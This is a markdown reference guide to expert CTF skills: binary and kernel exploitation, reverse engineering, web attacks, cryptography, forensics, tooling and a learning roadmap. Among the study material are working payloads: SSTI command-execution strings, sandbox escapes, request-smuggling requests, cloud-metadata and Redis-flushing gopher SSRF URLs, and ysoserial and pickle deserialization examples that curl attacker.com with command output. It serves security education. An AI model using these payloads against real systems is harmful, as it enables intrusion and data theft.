# Expert CTF Skills Master Reference (2024–2025)
> Source: Reddit security communities, ctf-hub.io, DEF CON CTF/HITCON/PlaidCTF analysis, CMU PPP, Maple Bacon team writeups, ctftime.org, reflare.com, securiumsolutions.com
> Last Updated: 2026-11-06

---

## Overview — What It Takes to Win Elite CTFs (DEF CON, HITCON, PlaidCTF, RealWorldCTF)

Top-tier CTF competitions (DEF CON CTF 2024/2025 won by **Maple Mallard Magistrates / PPP alliance**; PlaidCTF 2024 by **HypeBoy**) are no longer about knowing tools — they demand **research-grade security engineering** combined with **sub-hour exploit delivery**.

---

## 1. 🔥 Advanced Binary Exploitation (PWN)

### 1.1 Heap Exploitation — Modern Glibc (2.35+)
After glibc ≥ 2.34 removed `__malloc_hook` and `__free_hook`:
- **House of Apple 2**: Corrupts `_IO_wfile_jumps` vtable via `_IO_list_all` FSOP chain to achieve arbitrary code execution without hooks.
- **House of Emma**: Leverages `_IO_cookie_io_functions_t` vtable pointer to gain PC control.
- **House of Tangerine**: tcache poisoning through `mp_.tcache_bins` manipulation (glibc 2.35).
- **Large Bin Attack**: Corrupt `bk_nextsize` / `fd_nextsize` to overwrite arbitrary memory with a heap address.
- **Unsorted Bin Attack**: Write a large value (main_arena+offset) into an arbitrary address (classic for overwriting global variables pre-2.30).
- **TLS canary bypass**: Leak `libc.symbols['environ']` → walk stack → find saved RIP.

### 1.2 Kernel Exploitation (Linux LPE)
Essential for challenges on pwn.college, kernel-exploit-dojo, DEF CON finals:
```
Primitives to chain:
  KASLR bypass → kernel .text base leak (usually via /proc/kallsyms or speculative execution)
  SMEP bypass  → pivot to user ROP via kernel stack spray or cr4 modification
  SMAP bypass  → use physmap spray or kernel ROP exclusively
  KPTI bypass  → trampoline via swapgs_restore_regs_and_return_to_usermode
```
**Key exploits 2024–2025:**
- **DirtyPipe** (CVE-2022-0847) variations still appear in CTF kernels
- **Netfilter race conditions** (CVE-2023-32233 style) — UAF in `nftables`
- **io_uring misuse**: Kernel-side TOCTOU in older kernels via `io_uring` fixed-buffer manipulation
- **userfaultfd / FUSE race**: Still viable on 5.x kernels without `vm.unprivileged_userfaultfd=0`
- **modprobe_path overwrite**: Write path to world-writable script, trigger kernel module load via unknown ELF magic bytes

### 1.3 Browser / JIT Engine Exploitation
Dominant in HITCON, PlaidCTF browser pwn categories:
- **V8 Type Confusion**: Exploit JIT compiler's optimistic type assumptions → access out-of-bounds elements
- **JSCore (Safari) JIT bugs**: Similar type confusion in LLINT → DFG → FTL compilation tiers
- **Sandbox Escape chaining**: Browser exploit → Mojo IPC bug → renderer-to-browser process escape
- **WASM exploitation**: Corrupting WebAssembly memory bounds to achieve arbitrary R/W in V8 heap

### 1.4 Sandbox & VM Escape
- **Python jail escapes**: `__builtins__.__class__.__base__.__subclasses__()`, `().__class__.__bases__[0].__subclasses__()[N].__init__.__globals__`
- **JavaScript sandbox (vm module Node.js)**: `this.constructor.constructor('return process')()` pattern
- **Custom VM reverse-and-exploit**: Reverse the bytecode ISA, find OOB array access, convert to arbitrary write in host process

---

## 2. 🔬 Deep Reverse Engineering

### 2.1 Non-Standard Architectures
| Architecture | Toolchain |
|---|---|
| ARM / AArch64 | Ghidra (excellent ARM support), GDB multiarch, QEMU-user |
| MIPS / MIPS64 | IDA Pro MIPS module, Ghidra, `mipsel-linux-gnu-gdb` |
| RISC-V | Ghidra 10.3+ built-in, radare2 |
| PowerPC | Ghidra, `powerpc-linux-gnu-` toolchain |
| Xtensa (ESP32) | xtensa-lx106-elf-objdump, `esp-idf` toolchain |
| Custom VM bytecode | Manually map opcode table → Python interpreter emulator |

### 2.2 Automated Analysis Frameworks
```python
# Angr — symbolic execution for constraint solving
import angr, claripy

proj = angr.Project('./crackme', auto_load_libs=False)
flag_chars = [claripy.BVS(f'flag_{i}', 8) for i in range(32)]
flag = claripy.Concat(*flag_chars)
state = proj.factory.full_init_state(stdin=flag)
for c in flag_chars:
    state.solver.add(c >= 0x20, c <= 0x7e)

simgr = proj.factory.simulation_manager(state)
simgr.explore(find=0xDEAD_ADDR, avoid=0xBAD_ADDR)
if simgr.found:
    print(simgr.found[0].solver.eval(flag, cast_to=bytes))
```

```python
# Triton — dynamic taint analysis + SMT
from triton import TritonContext, ARCH, MODE, MemoryAccess, CPUSIZE
ctx = TritonContext(ARCH.X86_64)
ctx.setMode(MODE.ALIGNED_MEMORY, True)
# Instrument each instruction, track taint, generate path constraints
```

```python
# Qiling — full-system emulation for multi-platform binaries
from qiling import Qiling
from qiling.const import QL_VERBOSE

ql = Qiling(['./arm_binary'], '/usr/arm-linux-gnueabi', verbose=QL_VERBOSE.DEBUG)
ql.run()
```

### 2.3 Anti-Analysis Defeat Techniques
| Technique | Counter |
|---|---|
| `ptrace(PTRACE_TRACEME)` anti-debug | Patch NOP in binary or `LD_PRELOAD` hook returning 0 |
| `/proc/self/status` TracerPid check | `LD_PRELOAD` hook for `open()` / `read()` returning fake data |
| RDTSC timing checks | Pin on single CPU; replace with static values via ptrace |
| Code virtualization (VMProtect, Themida) | Trace execution log → extract opcode semantics manually |
| Control Flow Flattening (OLLVM) | Use D810 plugin (IDA) or angr's deobfuscation mode |
| String encryption | Set hardware breakpoint at decrypt routine output |

### 2.4 Bytecode Decompilation Matrix
| Format | Tool |
|---|---|
| Python `.pyc` | `uncompyle6`, `decompyle3`, `pycdc`, `dis` module |
| Java `.class` | `JADX`, `Procyon`, `CFR` |
| .NET/C# | `dnSpy`, `ILSpy`, `dotPeek` |
| Lua `.luac` | `luadec`, `unluac.jar` |
| Dalvik `.dex` (Android) | `JADX-GUI`, `apktool` + `smali` |
| WebAssembly `.wasm` | `wasm2wat`, `wasmdec`, `ghidra-wasm-plugin` |
| Solidity EVM bytecode | `Panoramix`, `ethervm.io/decompile`, `heimdall-rs` |

---

## 3. 🌐 Modern Web Exploitation

### 3.1 Server-Side Template Injection (SSTI) Payloads
```
Jinja2 (Python):  {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
Twig (PHP):       {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
Freemarker (Java):${"freemarker.template.utility.Execute"?new()("id")}
Velocity (Java):  #set($x='')##$x.class.forName('java.lang.Runtime').getMethod('exec',''.class).invoke($x.class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id')
Smarty (PHP):     {php}echo `id`;{/php}
Pebble (Java):    {% for i in range(0,1) %}{{ i.getClass().forName('java.lang.Runtime').getMethod('exec',i.getClass().forName('java.lang.String')).invoke(i.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id') }}{% endfor %}
```

### 3.2 Deserialization Attack Chains
- **PHP**: `unserialize()` → `__wakeup()` → `__destruct()` chain via `phpggc` gadget scanner
  ```bash
  phpggc Laravel/RCE1 system id -b   # generate base64 payload
  ```
- **Java**: `ysoserial` for CommonsCollections, Spring, Hibernate gadget chains
  ```bash
  java -jar ysoserial.jar CommonsCollections6 'curl http://attacker.com/`id`' | base64
  ```
- **Python Pickle**: 
  ```python
  import pickle, os
  class Exploit(object):
      def __reduce__(self):
          return (os.system, ('curl http://attacker.com/$(id)',))
  payload = pickle.dumps(Exploit())
  ```
- **Node.js**: Prototype pollution → `__proto__.constructor.prototype` → RCE via template engine or `child_process`

### 3.3 HTTP Request Smuggling
```
CL.TE (front-end uses Content-Length, back-end uses Transfer-Encoding):
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED

TE.CL (front-end TE, back-end CL):
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0
```
Tools: `smuggler.py`, Burp Suite HTTP Request Smuggler extension

### 3.4 Advanced SSRF
```
Cloud metadata targets:
  AWS:   http://169.254.169.254/latest/meta-data/iam/security-credentials/
  GCP:   http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01

Protocol pivoting via Gopher:
  gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0AFLUSHALL%0D%0A   (Redis)
  gopher://127.0.0.1:25/EHLO%20attacker.com%0D%0A               (SMTP)
```

### 3.5 JWT Attacks
| Attack | Condition | Exploit |
|---|---|---|
| Algorithm None | Server accepts `alg: none` | Remove signature, set `alg: none` |
| Algorithm Confusion RS256→HS256 | Server switches alg | Sign with public key as HMAC secret |
| Weak Secret | HMAC secret is guessable | `hashcat -a 0 -m 16500 token.jwt wordlist.txt` |
| JWK Set URL injection | `jku` / `x5u` header trusted blindly | Host malicious JWK set at attacker-controlled URL |
| Kid SQL Injection | `kid` used in SQL query | `kid: ' UNION SELECT 'secret'-- -` |

### 3.6 2024-2025 Web Trends
- **GraphQL depth/complexity attacks**: DoS via recursive queries; also introspection schema leakage
- **Race condition exploitation**: Limit-one bypass via concurrent requests (Burp Turbo Intruder)
- **Cache poisoning via unkeyed headers**: `X-Forwarded-Host`, `X-Original-URL`
- **OAuth PKCE bypass**: State parameter CSRF, redirect_uri manipulation
- **WebSocket hijacking (CSWSH)**: Forge cross-origin WS connections using CSRF techniques

---

## 4. 🔐 Advanced Cryptography (Expert Level)

### 4.1 Lattice-Based Attacks
```python
# LWE / Learning With Errors — standard lattice attack via SageMath
# BKZ reduction on lattice basis to find short vectors
from sage.all import *

# Approximate CVP via Babai's nearest plane
def babai_closest_vector(M, target):
    M = M.LLL()
    G = M.gram_schmidt()[0]
    t = target
    for i in reversed(range(M.nrows())):
        c = round((t * G[i]) / (G[i] * G[i]))
        t -= c * M[i]
    return target - t
```

### 4.2 Zero-Knowledge Proof (ZKP) Implementation Attacks (2024-2025 Trend)
- **Soundness flaw**: Verifier accepts proofs without actual witness knowledge due to incomplete constraint system
- **Underconstrained Circom circuits**: Missing `===` constraints allow fake witnesses
- **Plonk/Groth16 malleability**: Forging proofs when verification key is reused across different statements
- **zkSNARK trusted setup toxic waste**: If challenge values (`tau`) from ceremony are leaked, forging arbitrary proofs is trivial

### 4.3 Blockchain / Smart Contract Exploitation
```solidity
// Reentrancy (Ethereum)
// Attacker contract calls victim.withdraw() → before balance updated → calls back
contract Attack {
    IVictim victim;
    receive() external payable {
        if (address(victim).balance > 0) victim.withdraw(1 ether);
    }
    function attack() external payable { victim.deposit{value: 1 ether}(); victim.withdraw(1 ether); }
}

// Storage collision proxy attack
// proxy slot 0 = implementation address, logic contract slot 0 = owner
// Writing to 'owner' also overwrites implementation pointer
```
Key tools: `foundry` (forge, cast, anvil), `slither`, `echidna` (fuzzer), `mythril`, `heimdall-rs`

### 4.4 Side-Channel Attacks
- **Padding Oracle**: PKCS#7 CBC mode → 1 bit of decryption info per request → recover full plaintext in O(16 * 256) requests
- **Timing Attack**: Compare-then-branch leaks → measure response time variance across inputs
- **Power/EM analysis (hardware)**: ChipWhisperer platform for AES key recovery via correlation power analysis (CPA)
- **Cache timing (Spectre/Meltdown style)**: Flush+Reload, Prime+Probe in sandboxed kernel challenges

### 4.5 Post-Quantum Cryptography Attacks (Emerging 2025)
- **CRYSTALS-Kyber IND-CCA2 attacks**: Fault injection via Fujisaki-Okamoto transform weakness
- **CRYSTALS-Dilithium forgery**: Side-channel on polynomial NTT operations
- **NTRU attacks**: Low-density attacks via BKZ when parameters are weak

---

## 5. 🔍 Digital Forensics & Hardware

### 5.1 Memory Forensics — Advanced Techniques
```bash
# Volatility 3 — 2024 essential commands
vol3 -f dump.raw windows.pslist                        # process list
vol3 -f dump.raw windows.cmdline                       # command-line args
vol3 -f dump.raw windows.malfind                       # injected code detection
vol3 -f dump.raw windows.handles --pid 1234            # open handles
vol3 -f dump.raw windows.dumpfiles --pid 1234          # dump process memory
vol3 -f dump.raw linux.bash                            # bash history
vol3 -f dump.raw linux.check_syscall                   # rootkit syscall hook detection
vol3 -f dump.raw windows.registry.printkey --key "SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
```

### 5.2 Hardware & IoT
| Interface | Protocol | Tools |
|---|---|---|
| Serial console | UART (115200 8N1) | `minicom`, `screen /dev/ttyUSB0 115200` |
| JTAG debugging | IEEE 1149.1 | OpenOCD, `jtagulator`, `urjtag` |
| Flash reading | SPI (25-series chips) | `flashrom`, `Bus Pirate`, `CH341A` |
| I2C EEPROM | 24Cxx series | `i2cdetect`, `i2cdump` |
| RF / SDR | 433 MHz, 915 MHz, BLE | `rtl_433`, `gnuradio`, `universal-radio-hacker` |
| NFC | ISO 14443A/B | `proxmark3`, `libnfc` |

### 5.3 Firmware Analysis
```bash
binwalk -eM firmware.bin          # recursive extraction
binwalk -A firmware.bin           # CPU architecture detection
binwalk --entropy firmware.bin    # entropy analysis (encryption detection)
# After extraction:
find squashfs-root/ -name "*.conf" -o -name "*.key" | xargs grep -i "password\|secret\|key"
strings squashfs-root/usr/sbin/httpd | grep -E "flag|admin|root"
# Emulate with QEMU:
qemu-mips -L ./squashfs-root/ ./squashfs-root/usr/bin/app
```

### 5.4 Network Forensics
```bash
# PCAP analysis
tshark -r capture.pcap -Y 'http.request' -T fields -e http.host -e http.request.uri
tshark -r capture.pcap -Y 'tcp.stream eq 5' -w stream5.pcap
# Extract files from HTTP
tcpflow -r capture.pcap
# TLS decryption (if SSLKEYLOGFILE provided)
tshark -r capture.pcap -o "tls.keylog_file:keylog.txt" -Y http2
# DNS exfiltration detection
tshark -r capture.pcap -Y 'dns' -T fields -e dns.qry.name | sort | uniq -c | sort -rn
```

---

## 6. 🏆 Meta-Skills for Elite Competitive CTF

### 6.1 Attack/Defense (A/D) Automation Framework
Used by DEF CON finalists (PPP, Maple Bacon):
```
Tick-based A/D workflow:
1. Service drops → immediately run AFL++ / libFuzzer on binary
2. Exploit found → parameterize for all opponent IPs
3. Parallel flag submission script (async Python + aiohttp)
4. Autopatch: NOP vuln instruction via binary patching (pwntools `asm` + ELF patching)
5. Traffic sniffing: Capture opponent exploit traffic → reverse their approach
```

### 6.2 AI/LLM-Assisted CTF Solving (2024-2025)
Top teams increasingly use LLMs for:
- **Decompiler output summarization**: Feed Ghidra pseudocode → LLM explains algorithm
- **Fuzz harness boilerplating**: Generate initial harness from function signature
- **CTF hint extraction**: Search past writeups, CVE descriptions, academic papers via RAG
- **Cipher identification**: Feed ciphertext samples → LLM suggests algorithm family

### 6.3 Fuzzing at Scale
```bash
# AFL++ setup for CTF binary
AFL_SKIP_BIN_CHECK=1 afl-fuzz -i ./corpus -o ./findings -m none -Q -- ./chall @@
# libFuzzer (if source available)
clang -fsanitize=fuzzer,address -o fuzz_target fuzz_target.c
./fuzz_target -max_len=4096 corpus/
# Structure-aware fuzzing with Boofuzz
pip install boofuzz  # for network protocol targets
```

### 6.4 CTF Toolchain — 2025 Standard Stack
| Phase | Tool | Purpose |
|---|---|---|
| Binary analysis | IDA Pro / Ghidra / Binary Ninja | Decompilation |
| Dynamic debug | GDB + pwndbg / GEF | Live heap/stack inspection |
| Exploitation | pwntools | Socket + exploit primitives |
| Symbolic execution | angr | Automated constraint solving |
| Emulation | qiling + unicorn | Multi-arch binary emulation |
| Crypto math | SageMath | Number theory, lattices |
| Web proxy | Burp Suite Pro | HTTP intercept, scanner |
| Network analysis | Wireshark / tshark | PCAP forensics |
| Memory forensics | Volatility 3 | RAM dump analysis |
| Steganography | zsteg, stegsolve, steghide | Hidden data extraction |
| Hash cracking | hashcat (GPU) | Password / JWT secret cracking |
| Web scanning | ffuf, gobuster, feroxbuster | Directory/param fuzzing |
| Blockchain | foundry (forge, cast) | Solidity testing & exploitation |
| Fuzzing | AFL++, libFuzzer | Bug discovery automation |
| RE automation | angr, triton, frida | Dynamic instrumentation |

### 6.5 Speed & Research Skills
- **Academic paper speed-reading**: Key venues — USENIX Security, IEEE S&P, CCS, NDSS, ACM CCS
- **CVE-to-exploit time**: Top teams can go from CVE abstract to working PoC in < 2 hours
- **SageMath fluency**: Write lattice attacks, polynomial arithmetic, modular arithmetic in < 30 min
- **pwntools muscle memory**: Payload construction, packing/unpacking, GDB integration, process/remote switching

---

## 7. 📚 Recommended Learning Roadmap (Beginner → Expert)

### Stage 1: Foundation (0-3 months)
- picoCTF, CTFlearn, OverTheWire (Bandit, Natas, Narnia)
- pwn.college (ASU) — structured binary exploitation curriculum
- TryHackMe beginner paths

### Stage 2: Intermediate (3-9 months)
- HackTheBox CTF + Machines
- CSAW CTF, UMDCTF, GoogleCTF beginner challenges
- Learn GDB, pwntools, Ghidra basics
- Complete crypto challenges on CryptoPals (Matasano)

### Stage 3: Advanced (9-18 months)
- PicoCTF finals, LACTF, UIUCTF
- Read 5+ DEF CON / HITCON writeups weekly
- Practice kernel exploitation: pwn.college Kernel Security module
- Complete SageMath crypto challenges on CryptoHack

### Stage 4: Expert (18+ months)
- DEF CON CTF qualifiers (top 25 → DEF CON finals)
- PlaidCTF, HITCON, 0CTF, Real World CTF
- Contribute novel exploits / academic papers
- Build custom A/D automation infrastructure

---

## 8. 🔗 Key Resources

| Resource | URL | Focus |
|---|---|---|
| CTFtime | https://ctftime.org | Event calendar, writeup archive |
| pwn.college | https://pwn.college | Binary exploitation curriculum |
| CryptoHack | https://cryptohack.org | Modern cryptography challenges |
| CryptoPals | https://cryptopals.com | Crypto implementation attacks |
| HackTricks | https://book.hacktricks.xyz | Web/pwn/misc cheatsheet |
| LiveOverflow | https://youtube.com/@LiveOverflow | CTF video walkthroughs |
| ir0nstone notes | https://ir0nstone.gitbook.io | Binary exploitation notes |
| Nightmare CTF | https://guyinatuxedo.github.io | Pwn challenge writeups |
| pwn.red/pad | https://pwn.red | Heap exploitation patterns |
| Project Zero blog | https://googleprojectzero.blogspot.com | Advanced browser/kernel exploits |
